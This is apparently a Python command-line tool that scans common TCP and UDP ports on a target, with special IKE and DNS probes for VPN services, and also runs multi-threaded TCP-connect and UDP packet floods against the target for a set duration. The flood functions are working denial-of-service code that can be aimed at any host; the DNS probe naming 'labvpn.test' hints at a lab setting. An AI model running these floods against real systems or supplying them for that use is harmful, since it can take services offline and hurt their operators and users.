import socket
import threading
import time
import csv
import sys
import argparse
from concurrent.futures import ThreadPoolExecutor

TCP_PORTS = [21, 22, 53, 80, 135, 139, 443, 445, 1723, 3389, 5985, 8080]
UDP_PORTS = [53, 123, 137, 500, 1701, 4500]

def scan_tcp(target, port, timeout=0.6):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        res = s.connect_ex((target, port))
        return (port, "OPEN" if res == 0 else "CLOSED/FILTERED")
    except Exception:
        return (port, "FILTERED")
    finally:
        s.close()

def scan_udp_ike(target, port, timeout=1.0):
    # Send minimal probe (for 500 send IKEv2 SA_INIT header-like bytes, for 53 DNS query)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    try:
        if port == 53:
            payload = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06labvpn\x04test\x00\x00\x01\x00\x01"
        elif port == 500:
            # Minimal IKEv2 IKE_SA_INIT header (28 bytes)
            payload = b"\x11\x22\x33\x44\x55\x66\x77\x88" + b"\x00"*8 + b"\x21\x20\x22\x08\x00\x00\x00\x00\x00\x00\x00\x1c"
        else:
            payload = b"\x00\x00\x00\x00" + b"PROBE"
        s.sendto(payload, (target, port))
        data, _ = s.recvfrom(512)
        return (port, f"OPEN(resp={len(data)}B)")
    except socket.timeout:
        return (port, "OPEN|FILTERED")
    except ConnectionResetError:
        return (port, "CLOSED(ICMP)")
    except Exception as e:
        return (port, f"ERR({type(e).__name__})")
    finally:
        s.close()

def do_scan(target, out_csv):
    rows = []
    with ThreadPoolExecutor(max_workers=12) as ex:
        for port, state in ex.map(lambda p: scan_tcp(target, p), TCP_PORTS):
            rows.append(("TCP", port, state))
    for port in UDP_PORTS:
        _, state = scan_udp_ike(target, port)
        rows.append(("UDP", port, state))
    with open(out_csv, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["Protocol", "Port", "State"])
        w.writerows(rows)
    open_tcp = [r[1] for r in rows if r[0] == "TCP" and r[2] == "OPEN"]
    print(f"SCAN_DONE target={target} open_tcp={open_tcp} total_open_tcp={len(open_tcp)}")
    for r in rows:
        print(f"  {r[0]} {r[1]}: {r[2]}")

def tcp_flood_worker(target, ports, stop_time, counter, idx):
    sent = 0
    while time.time() < stop_time:
        for p in ports:
            if time.time() >= stop_time:
                break
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setblocking(False)
            try:
                s.connect_ex((target, p))
                sent += 1
            except Exception:
                pass
            finally:
                s.close()
    counter[idx] = sent

def udp_flood_worker(target, ports, stop_time, counter, idx):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b"X" * 512
    sent = 0
    while time.time() < stop_time:
        for p in ports:
            try:
                s.sendto(payload, (target, p))
                sent += 1
            except Exception:
                pass
        time.sleep(0.0005)
    s.close()
    counter[idx] = sent

def do_flood(mode, target, duration, threads, custom_ports=None):
    stop_time = time.time() + duration
    counter = [0] * threads
    if custom_ports:
        ports = custom_ports
    else:
        ports = [80, 445, 135, 1723, 5985] if mode == "tcp" else [53, 137, 1701, 5060, 8080]
    fn = tcp_flood_worker if mode == "tcp" else udp_flood_worker
    ts = [threading.Thread(target=fn, args=(target, ports, stop_time, counter, i)) for i in range(threads)]
    t0 = time.time()
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    dt = time.time() - t0
    total = sum(counter)
    print(f"FLOOD_DONE mode={mode} target={target} ports={ports} duration={dt:.2f}s packets={total} pps={total/dt:.1f}")

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("action", choices=["scan", "tcp_flood", "udp_flood"])
    ap.add_argument("target")
    ap.add_argument("--out", default="scan.csv")
    ap.add_argument("--duration", type=int, default=15)
    ap.add_argument("--threads", type=int, default=16)
    ap.add_argument("--ports", default="", help="Comma-separated custom ports")
    args = ap.parse_args()
    cports = [int(x) for x in args.ports.split(",") if x.strip()] if args.ports else None
    if args.action == "scan":
        do_scan(args.target, args.out)
    elif args.action == "tcp_flood":
        do_flood("tcp", args.target, args.duration, args.threads, cports)
    elif args.action == "udp_flood":
        do_flood("udp", args.target, args.duration, args.threads, cports)
